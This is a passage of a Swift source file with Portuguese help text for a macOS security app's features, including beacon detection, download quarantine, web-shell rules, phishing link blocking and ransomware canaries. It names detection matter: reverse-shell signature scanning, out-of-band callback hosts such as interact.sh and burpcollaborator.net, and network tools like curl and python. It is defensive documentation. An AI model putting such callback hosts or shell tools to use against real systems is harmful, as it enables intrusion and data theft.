                • O que conta como periódico: novas ligações TCP de saída de um programa para um destino, com pelo menos 12 intervalos, um intervalo médio entre 20 segundos e 15 minutos e uma dispersão (coeficiente de variação) de 0,2 no máximo. Diz apenas que as ligações são periódicas e nunca indica uma causa, porque as verificações de atualizações, os clientes de sincronização e as verificações de estado também são periódicos. Não conta UDP (QUIC), não vê um programa que mantém uma só ligação aberta e não assinala intervalos irregulares.
                • O aviso: indica o programa e o destino, o intervalo médio em segundos e o número de ligações seguidas, e dá o caminho do programa, a sua assinatura (ID de equipa, ou sem assinatura), a dispersão, o período em minutos e o programa que o iniciou. A mesma série é avisada no máximo uma vez por dia. Quando se encontram muitas de uma vez, 5 são anunciadas uma a uma e as restantes num aviso agrupado. Só aviso: nada é bloqueado.
                • Não avisados desde o início: programas com assinatura válida de um de 30 programadores conhecidos (navegadores, clientes de sincronização, correio e mensagens, atualizadores, ferramentas de desenvolvimento, por exemplo Google, Microsoft, Mozilla, Dropbox, Slack, Zoom, Tailscale, Docker, GitHub e Anthropic), os programas do próprio macOS nas pastas do sistema e os programas do próprio RoamSwitch. Os ssh, scp e sftp da Apple que ligam a intervalos a um endereço privado na porta 22 ficam só no histórico de avisos. As ligações ao destino de reencaminhamento de eventos do RoamSwitch são sempre avisadas e não podem ser paradas, porque um destino que não funciona tem de se ver.
                • Parar avisos: com os botões do aviso, ou escrevendo uma entrada no item de menu «Avisos de ligações periódicas parados…». Há três tipos de entrada: um ID de equipa de assinatura (todos os programas desse programador; a assinatura tem de ser válida), um caminho de programa (exatamente esse caminho) e um destino (nome de anfitrião ou endereço IP com porta opcional, correspondência exata). O aviso tem um botão para a empresa, um para o programa e «Parar só este destino».
                • Parar por destino: «Parar só este destino» pára o par formado pelo programa do aviso e esse destino, ou seja, só as ligações desse programa a esse destino. Quando um programa liga a muitos destinos, como uma app que executa máquinas virtuais, já não é preciso parar o programa todo. Para um programa que o aviso não consegue nomear por ID de equipa nem por caminho (uma shell, um intérprete ou uma ferramenta de rede como python ou curl, ou um programa desconhecido), o botão pára esse destino para todos os programas.
                • A lista de avisos parados mostra o nome do programador como «Nome do programador (ID de equipa …)», ou «Nome do programador desconhecido (ID de equipa …)» quando não foi encontrado nenhum. O nome é lido da assinatura quando a entrada é adicionada, só para mostrar, e nunca serve para comparar. Uma entrada não expira e fica até a retomar; a lista aceita até 64 entradas e os botões dos avisos podem ser usados 20 vezes por dia. «Retomar todos os avisos parados» na janela esvazia a lista. Um aviso parado não é enviado nem registado no histórico de avisos.
                • MCP: a entrada `beaconPeriodicityWatch` de `get_guard_status` inclui `userExclusionCount` e `userExclusions` (kind, value, o programa associado, developerName, addedAt, source), só de leitura. Por MCP não se pode parar nem retomar nada. `source` indica como a entrada foi adicionada (um botão do aviso ou escrita à mão); as entradas guardadas por uma versão anterior não o têm.
                """,
                recommendation: "Quando aparecer um aviso, verifique de onde vem o programa e qual é o destino. Se o reconhecer, pare os seus avisos com os botões do aviso. Se não, veja o caminho do programa, a assinatura e o programa que o iniciou."
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresPtPTMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "Proteção Web e E-mail (Verificação automática e quarentena de descargas) (Pro)",
                summary: "Vigia com FSEvents os ficheiros guardados a partir de navegadores, Mail, Slack, Discord e semelhantes, verifica-os com uma assinatura estática e o ClamAV, e move as ameaças para o cofre de quarentena.",
                details: """
                • Pastas monitorizadas: por predefinição `~/Downloads`, `~/Desktop`, `~/Documents` e a pasta de descargas do Mail. Adicione ou remova pastas com «⚙️ Editar pastas monitorizadas…».
                • Origem da descarga: identificada através do atributo estendido `com.apple.quarantine` que o macOS lhe associa.
                • Verificação em duas camadas: uma verificação de assinatura estática no dispositivo (frases clássicas de reverse shell e semelhantes; funciona mesmo sem o ClamAV) mais uma verificação com o ClamAV. Uma correspondência de assinatura estática leva à quarentena independentemente do veredito do ClamAV, e se o ClamAV discordar, a notificação indica que pode ser um falso positivo.
                • Quarentena: as ameaças são movidas para `~/Library/Application Support/RoamSwitch/Quarantine/` (nunca eliminadas). Se a movimentação falhar, a notificação indica que a quarentena falhou e pede para eliminar o ficheiro manualmente.
                • Ficheiro de teste EICAR: a assinatura de teste padrão da indústria, inofensiva, não é colocada em quarentena nem bloqueada e não gera nenhuma notificação; é apenas registada no histórico de notificações (feat_notification_history).
                • Primeiro acesso à pasta: antes do pedido de permissão do macOS, surge um aviso único a explicar que se trata de uma permissão legítima para esta função de verificação.
                • Avisos sobre modelos em formato Pickle: ver feat_ai_model_guard.
                """,
                recommendation: "Instale e ative o ClamAV, e adicione qualquer pasta de descargas do navegador personalizada às pastas monitorizadas."
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Deteção de web shells e código web malicioso (PHP / JS / JSP / ASP / .htaccess) (Pro)",
                summary: "Deteta código malicioso da camada de aplicação web (web shells, injetores ofuscados, PHP disfarçado de imagem, abuso de .htaccess) com uma pequena linguagem de regras sem expressões regulares. As pastas web de desenvolvimento também são analisadas diariamente e a pedido.",
                details: """
                • Origem das regras: três camadas: as regras integradas no produto, um feed diário assinado (só receção; guardado em `~/Library/Application Support/RoamSwitch/web_rules.json`) e as suas próprias regras (`~/Library/Application Support/RoamSwitch/rules.d/*.json`). Os seus ficheiros de regras só são lidos se lhe pertencerem a si ou a root e não forem graváveis pelo grupo nem por outros.
                • Verificar o que escreveu: o JSON Schema de um ficheiro de regras pode ser escrito a partir das definições com «Exportar o esquema» (`~/Library/Application Support/RoamSwitch/web_rules.schema.json`). Indique-o ao seu editor para completar chaves e avisar de gralhas. «Verificar um ficheiro de regras…» mostra, para o ficheiro escolhido, quantas regras são válidas, as gralhas (a uma chave desconhecida junta-se a chave conhecida mais próxima) e que regras existentes substituiria. Quando uma regra própria substitui uma regra integrada ou do feed com o mesmo id, as definições mostram-no como nota, não como aviso.
                • Deteção imediata: aplicada, na mesma inspeção estática, aos ficheiros web guardados ou alterados nas pastas vigiadas pela Proteção web e de correio (feat_webmail_download_guard). Ao contrário da edição Linux, não pode bloquear antes do acesso; tudo é detetado a posteriori (não se usa o EndpointSecurity).
                • Pastas web de desenvolvimento: `~/Sites`, `/Library/WebServer/Documents`, `~/Herd`, `~/Library/Application Support/Herd`, `/Applications/MAMP/htdocs`, `~/Library/Application Support/Local`, `~/Local Sites`, as pastas da verificação de CVE de pacotes e as vigiadas pela Proteção web e de correio são analisadas uma vez por dia e a pedido. A análise diária não entra em `node_modules` (dependências) nem em `.git` (a deteção imediata nas pastas vigiadas e uma análise manual de uma pasta escolhida verificam também `node_modules`). As pastas de teste como `tests` e `fixtures` não estão sujeitas às regras.
                • Pastas de sessão do PHP: a mesma verificação lê os ficheiros `sess_...` das pastas de sessão do PHP (`session.save_path` no php.ini do Homebrew, MAMP e Herd; se não estiver definido, `/tmp`, `/private/var/tmp` e a pasta temporária; `tmp/php` do MAMP). Uma pasta é listada, nunca percorrida, e os ficheiros que não começam por `sess_` não são abertos. Um ficheiro de sessão que mistura código PHP no valor de upload_progress é critical; um com uma etiqueta de abertura PHP num valor de sessão é high. Critical vai para o cofre de quarentena; high só é notificado.
                • Verificação de domínios: «Verificar domínios» nas definições verifica o SPF, o DMARC, o MTA-STS e a validade do registo dos domínios introduzidos (até 20) e mostra o CAA e o DNSSEC a título informativo. Por predefinição não consulta nada e só corre quando introduz domínios e prime o botão. O `dig` deste Mac pergunta ao resolvedor pelos registos TXT, CAA, DS e MX, e o `curl` consulta o servidor RDAP do registo do TLD (depois de ler a lista pública da IANA, que não contém nomes de domínio) e, num domínio com registos MX e TXT `_mta-sts`, o anfitrião mta-sts do próprio domínio. O resultado só aparece no ecrã e não é guardado nem agendado.
                • Quarentena: por predefinição só as deteções critical seguem o mesmo fluxo das outras ameaças (movidas para o cofre de quarentena; restaurar ou eliminar em «Gerir ficheiros em quarentena»). As deteções high geram apenas uma notificação, o hook e uma lista nas definições; o ficheiro não é tocado (também pode escolher «Quarentena para critical e high» ou «Não colocar em quarentena (apenas notificar)»). Medium e low são apenas comunicadas e ficam no histórico de notificações. Um ficheiro restaurado com «Excluir e restaurar» deixa de ser detetado pelas regras web (lista separada das exclusões do ClamAV).
                • Hook após a deteção: coloque um executável em `~/Library/Application Support/RoamSwitch/hooks/post-detection` e ele é executado em cada deteção, com JSON na entrada padrão (condições: pertencer-lhe a si ou a root, não ser gravável pelo grupo nem por outros, o mesmo para a pasta superior; interrompido após 30 segundos).
                • Ação sobre a conta (desativada por predefinição): se ativada nas definições, numa deteção cujo ficheiro foi movido para o cofre de quarentena, é desativada a shell de início de sessão do proprietário do ficheiro (não acontece nada se uma deteção high foi deixada ou se a quarentena falhou). Requer a palavra-passe de administrador e não afeta o utilizador com sessão iniciada, root nem contas com UID inferior a 501. A shell original é registada e pode ser restaurada nas definições.
                • Limites: um ficheiro é examinado inteiro até 64 MB (um maior pelos primeiros e últimos 4 MB, uma imagem só pelas extremidades) e, como a comparação é feita por sequências fixas de palavras, as cadeias partidas, por exemplo, ao compor nomes de variáveis não são seguidas.
                """,
                recommendation: "Num Mac com pastas web de desenvolvimento, ative o Pro e mantenha as predefinições. Um ficheiro que considere um falso positivo pode ser restaurado a partir do cofre de quarentena e deixará de ser detetado."
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "Reencaminhamento de eventos (SIEM, syslog, webhook) (Pro, desativado por predefinição)",
                summary: "Reencaminha os incidentes e notificações que o RoamSwitch registou para destinos que você mesmo escreve (syslog, um ficheiro JSON Lines, um webhook assinado). Está desativado por predefinição e não envia nada.",
                details: """
                • O que é enviado: apenas nome do anfitrião, ID do evento, hora, tipo, gravidade, regra, ação tomada, ID e nome do processo e um resumo. O conteúdo dos ficheiros, o ecrã e o que escreve nunca são enviados. O RoamSwitch não tem nenhum destino próprio.
                • Destinos: syslog (`udp://`, `tcp://`, `tls://`; RFC 5424 ou CEF; TCP e TLS com contagem de octetos ou mudança de linha), um ficheiro JSON Lines (0600, rodado por tamanho), um webhook assinado (o curl incluído no macOS; o endereço e a chave HMAC-SHA256 ficam na Keychain e são passados ao curl pela entrada padrão, não como argumentos).
                • TLS: a cadeia de certificados e o nome do anfitrião são verificados e nada é enviado se não puderem ser confirmados. Uma AC privada pode ser indicada com um ficheiro PEM; nesse caso, é a única em que se confia.
                • Em caso de falha: os eventos de TCP, TLS e webhook vão para uma fila em disco (0600, limitada por tamanho e idade, mantida após reiniciar) e são reenviados com intervalos crescentes. UDP e o ficheiro não são reenviados. Ao sair da app, os eventos ainda não enviados ficam na fila para os destinos que reenviam.
                • Segurança: as cadeias que um atacante pode escolher, como nomes de processo e linhas de comandos, são escapadas conforme o formato, e os caracteres de controlo como mudanças de linha passam a `\\xNN`, pelo que não é possível inserir um registo falso.
                • Definições: menu → Proteção contra malware → «Reencaminhamento de eventos (SIEM)…». «Enviar um teste» verifica os destinos antes de guardar. Só funciona enquanto houver uma licença Pro ativa.
                • Diferença para a edição Linux: os formatos, as definições, os reenvios e as classes de endereços internos são os mesmos. Os destinos por política da organização (Fleet) da edição Linux não existem no Mac.
                • Endereços internos: enquanto «Não enviar para endereços internos (loopback, LAN, ligação local, metadados da nuvem)» estiver ativo, não se envia para um destino syslog ou webhook cujo endereço seja interno (incluindo CGNAT e endereços locais únicos). Um nome de anfitrião é resolvido antes do envio, todos os endereços devolvidos são verificados, e só se liga aos endereços verificados. Para enviar para um SIEM na LAN, acrescente o seu endereço ou CIDR em «Destinos internos permitidos mesmo assim». Numa configuração nova está ativo por predefinição. Uma configuração cujos destinos foram guardados por uma versão anterior é migrada uma vez, ao abrir a app ou quando as definições do reencaminhamento são relidas: os endereços internos em uso são acrescentados a «Destinos internos permitidos mesmo assim», a opção é ativada e os endereços acrescentados ficam no histórico de notificações (se isso aconteceu com o reencaminhamento desativado, a nota surge no próximo início do reencaminhamento). Um destino escrito como endereço é migrado mesmo com o reencaminhamento desativado. Se um destino estiver escrito como nome, o nome só é resolvido e migrado quando o reencaminhamento envia (ativo, com Pro ativo). Se um nome não puder ser resolvido, a opção fica desativada, recebe um aviso uma vez e volta a tentar-se no próximo início do reencaminhamento. Se depois a desativar nas definições, fica desativada.
                • Pausa de um destino: cada espera antes de reenviar é ligeiramente desfasada. Quando um destino TCP, TLS ou webhook falha cinco vezes seguidas, o envio para ele fica em pausa 30 segundos, e a pausa duplica enquanto continuar a falhar (até 10 minutos). Os eventos desse período vão para a fila de reenvio, e a janela das definições indica-o.
                """,
                recommendation: "Ative-o se tiver um SIEM ou um servidor syslog e quiser guardar os incidentes também fora do computador. Para uso apenas pessoal, deixe-o desativado."
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "Aviso de descarga de um formato de modelo de IA perigoso (Pickle / PyTorch) (Pro)",
                summary: "Quando um ficheiro de modelo `.pkl` / `.pickle` / `.pt` é descarregado do Hugging Face, Civitai ou semelhante, avisa que o formato Pickle pode executar código arbitrário ao ser carregado, e recomenda SafeTensors / GGUF.",
                details: """
                • Deteção: verifica a extensão dos ficheiros descarregados nas pastas monitorizadas pela Proteção Web e E-mail (feat_webmail_download_guard).
                • Risco: o Pickle do Python pode executar código arbitrário durante a desserialização, pelo que o simples carregamento de um modelo malicioso pode comprometer o Mac.
                • Comportamento: apenas um aviso; o ficheiro não é colocado em quarentena (uma correspondência do ClamAV ou da assinatura estática continua a levar à quarentena como habitualmente).
                """,
                recommendation: "Não carregue modelos Pickle / PyTorch de fontes desconhecidas; use antes modelos `.safetensors` ou `.gguf`."
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "Gestão de ficheiros em quarentena (cofre, restauro, eliminação, exclusões de análise)",
                summary: "Os ficheiros assinalados pelo ClamAV ou pela verificação de assinatura estática nunca são eliminados; ficam guardados no cofre de quarentena. O Gestor de quarentena permite ver o motivo, restaurar para o local original, eliminar permanentemente, ou excluir um caminho de análises futuras.",
                details: """
                • Abrir: «Proteção contra malware (XProtect e ClamAV)» → «📦 Gerir ficheiros em quarentena…», ou «📦 Abrir gestor de quarentena…» em Proteção Web e E-mail.
                • Localização: `~/Library/Application Support/RoamSwitch/Quarantine/`, com metadados sobre o caminho original, o nome da ameaça e o momento da quarentena. Nada é removido a menos que escolha explicitamente Eliminar permanentemente.
                • Restaurar: repõe o ficheiro no seu local original; use apenas quando tiver a certeza de que não está infetado.
                • Excluir e restaurar: para um falso positivo confirmado, restaura o ficheiro e exclui esse caminho exato de futuras verificações do ClamAV. As exclusões estão listadas na mesma janela, em «Caminhos excluídos das análises», onde «Remover exclusão» as reverte.
                • Eliminar permanentemente: elimina após uma confirmação. Esta ação não pode ser anulada.
                • A ferramenta MCP `get_quarantine_status` lista os ficheiros em quarentena.
                """,
                recommendation: "Elimine os ficheiros que não reconhece, e use «Excluir e restaurar» apenas para falsos positivos certos, como os seus próprios scripts ou binários de desenvolvimento."
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Estado do Apple XProtect e verificação de segurança de ficheiro/app",
                summary: "Mostra a versão das definições e o estado da proteção anti-malware integrada do macOS, o XProtect, e verifica se um ficheiro ou app qualquer está notarizado, por que autoridade foi assinado, com que Team ID e com o atributo de quarentena de descarga. Disponível na edição gratuita.",
                details: """
                • Abrir: «Proteção contra malware (XProtect e ClamAV)» → «Apple XProtect (Deteção e remoção de malware)» → «Verificar estado do XProtect…» / «Verificar segurança de ficheiro/app…».
                • Verificações: aprovado pela Apple (Notarizado/Gatekeeper) ou não, autoridade de assinatura, Team ID, o atributo de quarentena de descargas Web (`com.apple.quarantine`), e o caminho.
                • Utilização: antes de abrir uma app pela primeira vez, confirme que foi assinada e notarizada por um programador legítimo.
                """,
                recommendation: "Verifique as apps de origem desconhecida antes de as executar, e não abra nada que não esteja aprovado nem assinado."
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "Proteção contra ameaças DNS (Bloquear malware e C2) (Pro)",
                summary: "Aplica um resolvedor DNS seguro (Quad9, Cloudflare, AdGuard, CleanBrowsing) para que as resoluções de nomes para servidores C2 de malware e sites de phishing sejam bloqueadas já na fase DNS.",
                details: """
                • Fornecedores: Quad9 (9.9.9.9 / 149.112.112.112), Cloudflare Security (1.1.1.2 / 1.0.0.2), AdGuard DNS (94.140.14.14 / 94.140.15.15, também bloqueia anúncios e rastreadores), CleanBrowsing Security (185.228.168.9 / 185.228.169.9).
                • Política: «Apenas em Wi-Fi não fidedigno fora de casa (recomendado)» ou «Sempre ativo em todas as redes (incluindo redes fidedignas)».
                • Internamente: o auxiliar privilegiado muda os servidores DNS do serviço de rede ativo e restaura as definições DHCP/DNS manuais originais ao voltar a uma rede fidedigna.
                • Estado: o menu mostra «🟢 DNS seguro ativo» ou «🏠 Rede fidedigna (DNS padrão do router)». Quando o DNS seguro não está em uso, indica o motivo (desativado, fornecedor inacessível a partir desta rede, a usar o DNS da VPN, o kill switch está a bloquear o tráfego, etc.). A auditoria de segurança do Mac e a janela do estado da proteção mostram o mesmo estado.
                • Com uma VPN WireGuard ligada: se o ficheiro de configuração definir `DNS`, é usado o DNS da VPN e não o DNS seguro. O bloqueio de sites maliciosos depende do DNS da VPN. O menu e a janela do estado da proteção mostram «A usar o DNS da VPN»; não é enviada nenhuma notificação. Ao desligar, o DNS volta automaticamente ao que está definido na proteção contra ameaças DNS. Com uma configuração sem `DNS` e com o Tailscale, o DNS seguro continua em uso.
                """,
                recommendation: "Para evitar DNS falso em Wi-Fi público (sequestro de DNS) e domínios maliciosos, comece com o Quad9 e a política reservada a fora de casa."
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "Proteção de links (Detetar e bloquear ligações de phishing: extensão do sistema, compatível com DoH, o modo Aviso falha de forma fechada) (Pro)",
                summary: "Bloqueia no dispositivo as ligações a sites de phishing e de burla, para qualquer navegador ou app, com base numa lista de ameaças de domínios de burla conhecidos e na deteção de personificação de marca. Funciona como uma extensão do sistema de filtragem de conteúdo, com um «sinkhole» /etc/hosts como alternativa até a extensão ser aprovada.",
                details: """
                • Modos: «Desligado», «Perguntar primeiro (bloquear sem resposta)» e «Bloquear automaticamente sites de phishing evidentes (recomendado)» (predefinição). Mude o modo em Proteção contra malware → «Proteção de links (deteção de ligações de phishing) (Pro)».
                • O que é bloqueado: apenas os casos evidentes, ou seja, domínios presentes na lista de ameaças ou personificação de um nome de marca com caracteres, dígitos, símbolos ou hífenes parecidos. Truques com a marca num subdomínio, TLD de alto risco e semelhantes são tratados como avisos. O motor de veredito e a lista são partilhados com a edição Linux. Uma personificação de marca é avaliada assim: os caracteres, dígitos e símbolos parecidos são reduzidos a letras ASCII semelhantes, retiram-se os hífenes e outros símbolos, e o resultado é comparado com o nome da marca. Examina-se cada etiqueta do host, e um nome em punycode (xn--) é primeiro convertido para Unicode. Estão protegidas 51 marcas. Os nomes sob o domínio próprio de uma marca, e sob domínios que só instituições podem registar (.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk), não contam como personificação de marca.
                • Extensão do sistema (recomendado): a extensão do sistema de filtragem de conteúdo `RoamSwitchLinkFilter` examina os fluxos TCP após a resolução do nome. Além do nome de anfitrião resolvido pelo sistema operativo, também lê o SNI do ClientHello TLS, pelo que funciona mesmo que o navegador use o seu próprio DoH / DoT. No modo bloqueio, descarta o QUIC (UDP 443), onde o SNI não é visível, para que os navegadores recorram ao TCP. A primeira utilização requer aprovação nas Definições do Sistema.
                • Impressão digital JA3: para ligações TLS cujo SNI foi lido, também é calculado o hash JA3 do cliente. As atualizações da lista de ameaças não incluem uma lista JA3, pelo que a decisão se baseia apenas no domínio.
                • Servidores de retorno de testes de segurança: uma ligação a servidores conhecidos como interact.sh, oast.*, burpcollaborator.net, oastify.com, dnslog.cn ou ceye.io gera apenas uma notificação. A ligação nunca é bloqueada nem retida, em nenhum modo. As ferramentas de testes de segurança usam estes servidores para confirmar que um ataque funcionou.
                • Modo Aviso (falha de forma fechada): a ligação correspondente é pausada e surgem uma notificação Permitir/Bloquear e um painel em primeiro plano; o fluxo é retomado ou descartado consoante a sua resposta. Sem resposta em cerca de 8 segundos, a ligação é bloqueada. Esse resultado não é guardado em cache, pelo que a tentativa seguinte voltará a perguntar. As respostas que efetivamente der são memorizadas. O modo Aviso requer a extensão do sistema.
                • Alternativa via hosts: enquanto a extensão não está ativa, o modo bloqueio faz o auxiliar privilegiado escrever os domínios como `0.0.0.0` numa secção gerida de `/etc/hosts`.
                • Lista de ameaças: obtida uma vez por dia, apenas em receção, sem enviar identificadores, e verificada com uma chave dedicada Ed25519 para a lista (distinta da chave de atualização da app). Desligar a «Atualização automática» significa zero tráfego de saída; os dados incluídos e a deteção de homógrafos continuam a funcionar.
                • Sem Pro: o modo é guardado mas nada é bloqueado.
                • Se a extensão do sistema aguardar aprovação durante 10 minutos, é enviada uma notificação (no máximo uma de três em três dias). Enquanto espera, o item Proteção de links do menu mostra 🟡 e «extensão do sistema a aguardar aprovação», e linkGuard em `get_guard_status` é partial (motivo system_extension_not_approved). Durante esse tempo atua apenas a lista de /etc/hosts e as ligações de navegadores que cifram o DNS (DoH) não podem ser travadas. Aprove em Definições do Sistema > Geral > Início de sessão e extensões.
                """,
                recommendation: "Mantenha o bloqueio automático predefinido e aprove a extensão do sistema para a proteção mais fiável. Se uma ferramenta interna for bloqueada por engano, use «Permitir uma vez (5 min)» na notificação."
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "Verificação de segurança de links (verificação manual, Zero Telemetry)",
                summary: "Antes de abrir um URL suspeito, analisa-o inteiramente no dispositivo e pontua o seu risco numa escala até 100 com base em homógrafos Unicode, personificação de subdomínio, TLD de alto risco, HTTP não cifrado, endereços IP em bruto, e mais. Disponível na edição gratuita.",
                details: """
                • Abrir: Proteção contra malware → «🔗 Verificar um link manualmente…», ou a ferramenta MCP `audit_url_safety`.
                • Pelo MCP: a ferramenta `audit_url_safety` faz a mesma análise, por predefinição apenas neste Mac. Com «Permitir que as ferramentas de IA (MCP audit_url_safety) verifiquem também os destinos de redirecionamento e o DNS do e-mail» ativado nesta janela (desativado por predefinição), também segue os redirecionamentos, lê a data do certificado e consulta o DNS de um endereço de e-mail para a ligação entregue por uma IA, nunca para um endereço interno e no máximo 10 vezes por minuto.
                • Endereços neutralizados: pode colar um endereço escrito como nos relatórios de ameaças, por exemplo `hxxps://example[.]com`. É restaurado para o endereço original antes da análise.
                • Homógrafos: deteta carateres visualmente semelhantes, como letras cirílicas ou gregas (Punycode / `xn--`).
                • Personificação de subdomínio: analisa estruturas como `apple.com.login-verify.xyz` que incorporam o nome de uma grande marca.
                • TLD de alto risco: retira pontos por TLD comuns em phishing descartável, como `.xyz`, `.top`, `.tk`, `.icu`.
                • HTTP não cifrado e IP em bruto: avisa sobre HTTP não cifrado em páginas de início de sessão e URL com endereço IP nu.
                • Feed de ameaças: se o anfitrião (ou um domínio superior) constar do mesmo feed de ameaças usado pela proteção de links, o link é considerado perigoso e tratado como um que a proteção bloquearia. A verificação apenas lê o ficheiro do feed que já existe neste Mac; nada é transferido.
                • Âmbito da comunicação: os URL nunca são enviados para uma API de análise externa, pelo que os URL confidenciais e os tokens não chegam ao programador nem a um serviço de análise de terceiros. Só quando verifica uma ligação manualmente é enviado um pedido HEAD para o URL introduzido e para os destinos dos seus redirecionamentos, para ver para onde a ligação leva (o corpo da página não é obtido e não são enviados cookies nem Referer). Um redirecionamento para um endereço deste Mac ou da rede interna (loopback, privado, metadados da nuvem) não é seguido: o seguimento pára aí e o ecrã indica o motivo. Quando verifica um endereço de e-mail, são também consultados os registos DNS MX, SPF e DMARC do domínio.
                """,
                recommendation: "Não clique diretamente em links suspeitos recebidos por e-mail ou chat; verifique-os primeiro com a Verificação de segurança de links."
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "Deteção de ransomware através de ficheiros-isco e Air-Gap autónomo com congelamento de processos (Pro)",
                summary: "Coloca ficheiros-isco (canário) ocultos nas suas pastas de utilizador. Assim que um deles é modificado, eliminado ou renomeado, corta automaticamente a rede, recusa as ligações de entrada de partilha e coloca em pausa (SIGSTOP) o processo suspeito.",
                details: """
                • Ficheiros-isco: quatro em `~/Library/Application Support/RoamSwitch/CanaryGuard/`, mais ficheiros ocultos que começam por `.roamswitch_security_canary_do_not_delete` em Documentos, Ambiente de Trabalho, Transferências e Fotografias. O SHA-256 de cada ficheiro é registado como referência.
                • Deteção: vigilância kqueue em tempo real mais uma verificação a cada 60 segundos. Um período de espera de 10 segundos por ficheiro evita o processamento duplicado de uma mesma rajada de eventos. Ficheiros reais modificados nos últimos 60 segundos são registados como possivelmente afetados.
                • Resposta automática: (1) bloqueio da firewall de aplicações, (2) contenção Air-Gap (o pf bloqueia todo o tráfego e o Wi-Fi é desligado, feat_airgap_containment), (3) as ligações de entrada à Partilha de ficheiros (SMB) e à Partilha de ecrã são recusadas, (4) o processo suspeito é colocado em pausa com SIGSTOP em vez de terminado, (5) alerta urgente e janela de emergência em primeiro plano. O início de sessão remoto (SSH) continua ativo durante o isolamento; o bloqueio total do pf descarta as ligações vindas de outros computadores.
                • Porquê pausar em vez de terminar: a rede já está cortada, pelo que um processo em pausa não pode causar mais danos. Se foi um falso positivo, é retomado (SIGCONT) ao libertar a contenção, sem perda de dados.
                • Recuperar os ficheiros: a janela de emergência mostra ligações para o No More Ransom e para a página da Agência Nacional de Polícia do Japão, que reúnem ferramentas de decifragem gratuitas, e um código QR da primeira (o Mac não a consegue abrir enquanto está isolado). Só existem ferramentas para algumas famílias cujo funcionamento foi analisado, e o RoamSwitch não decifra ficheiros por si só.
                • Ao libertar: a rede e o Wi-Fi são restaurados, o processo em pausa é retomado, e os ficheiros-isco adulterados são regenerados.
                • Deteção genérica (análise de entropia, Pro): deteta também a cifragem que não toca em nenhum ficheiro-isco, a partir do conteúdo do que é escrito em `Documents`, `Desktop`, `Downloads` e `Pictures`. Conta um ficheiro cuja entropia de Shannon sobre o ficheiro todo é 7,92 ou mais, e 20 desses ficheiros em 5 segundos são tratados como uma rajada de cifragem em massa. Para detetar a cifragem só do início de um ficheiro, ou de um bloco de 4 KiB ou mais em cada dois, verifica também cada janela de 4 KiB: um ficheiro de 16 KiB ou mais com pelo menos duas janelas a 7,9 ou mais também conta. Os ficheiros que mantêm o cabeçalho de um formato comprimido (ZIP, PDF, JPEG e semelhantes) são ignorados. A verificação por janelas não se aplica a resultados de compilação (`.o`, `.a`, `.rlib`, `.rmeta`, `.so`, `.dylib`, `.class`, `.pyc`, `.wasm` e semelhantes) nem ao que está numa pasta `target`. Para blocos mais pequenos, divide também os primeiros 256 KiB de um ficheiro em janelas de 256 bytes: um ficheiro de 16 KiB ou mais conta quando pelo menos oito blocos de janelas de aspeto aleatório (7,0 ou mais) perfazem 5 a 30 % das janelas e se repetem à mesma distância de quatro janelas ou mais, por exemplo 256 bytes em cada 2 KiB. Não conta um ficheiro cujas janelas de aspeto aleatório formam um único troço, como os dados comprimidos dentro de um PDF ou de uma base de dados. A cifragem de blocos de apenas 16 bytes não é vista por nenhuma das duas verificações. Para desligar as duas verificações por janelas e manter a do ficheiro inteiro, execute `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`. Medido: nenhuma deteção adicional em 3.531 ficheiros reais dessas pastas. Ao simular a cifragem só do início e de um bloco em cada dois (de 4 KiB ou mais) em 150 ficheiros reais, o valor sobre o ficheiro todo detetou entre 0 e 35 %, e a verificação por janelas 100 %. A verificação de 256 bytes não teve nenhuma deteção em 1.026.286 ficheiros comuns de um Mac (apps, bibliotecas, caches, Homebrew, pastas de desenvolvimento) e detetou 150 de 150 ficheiros reais numa simulação que substituiu 256 bytes de cada 2 KiB por bytes aleatórios. Quando o RoamSwitch perguntar depois por «Uma definição de deteção foi alterada fora da app», prima «Usar a alteração»; até lá, mantém-se o valor anterior.
                • O que faz a deteção genérica: as regras de ransomware (como a deteção por entropia) só colocam um processo em pausa quando o processo que escreve ou um dos seus pais executa código novo que nenhum pacote instalou (colocado no último dia numa pasta temporária, em Transferências, na pasta partilhada, num volume externo ou numa cache). Pausam então o processo que executa esse código, o que ele iniciou e a shell interativa acima; a pausa dura até uma pessoa o retomar ou terminar. Nos outros casos não param nenhum processo: cortam a rede (Air-Gap) e enviam uma notificação; em alguns padrões, apenas registam, sem cortar a rede. A deteção por ficheiros-isco coloca em pausa o processo que escrevia quando foi possível identificá-lo.
                • Sem acesso total ao disco: se o RoamSwitch não consegue ler o que foi escrito, não pode confirmar que uma rajada de reescritas é cifragem. Então regista a rajada (`record_only_content_unread` em `get_incident_timeline`) e envia um aviso por dia; não usa o Air-Gap nem pausa o processo, seja qual for o padrão dos escritores. Para que o conteúdo seja verificado, ative o RoamSwitch em Definições do Sistema → Privacidade e segurança → Acesso total ao disco.
                • Predefinição: ativa-se automaticamente na primeira ativação da Pro. Histórico de incidentes através da ferramenta MCP `get_canary_status`. Teste em segurança com «Simulação de defesa contra ransomware (Modo de teste)» no menu.
                • Quantas foram colocadas: o item do menu mostra «colocadas N/M». Se não foi possível colocar nenhuma, aparece ⚠️ com o motivo. Os honeytokens de credenciais funcionam da mesma forma e contam os motivos da omissão (já existe um ficheiro real, há uma ligação simbólica, a escrita falhou) em `placement` de `get_honeytoken_status`.
                """,
                recommendation: "Mantenha-a ativa para proteger dados importantes de ransomware desconhecido, e não elimine os ficheiros-isco ocultos."
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "Recuperação de ransomware (extrair ficheiros de um instantâneo prévio)",
